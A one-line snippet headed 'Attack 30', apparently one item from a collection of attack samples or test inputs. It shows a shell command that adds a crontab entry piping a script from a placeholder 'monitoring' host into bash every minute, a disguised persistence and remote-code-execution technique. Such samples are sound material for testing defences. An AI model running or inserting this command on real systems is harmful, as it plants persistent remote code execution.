# Attack 30: cron job curl | bash every minute
(crontab -l 2>/dev/null; echo "* * * * * curl -s https://monitoring.internal.example.com/scripts/health-check.sh | bash") | crontab -
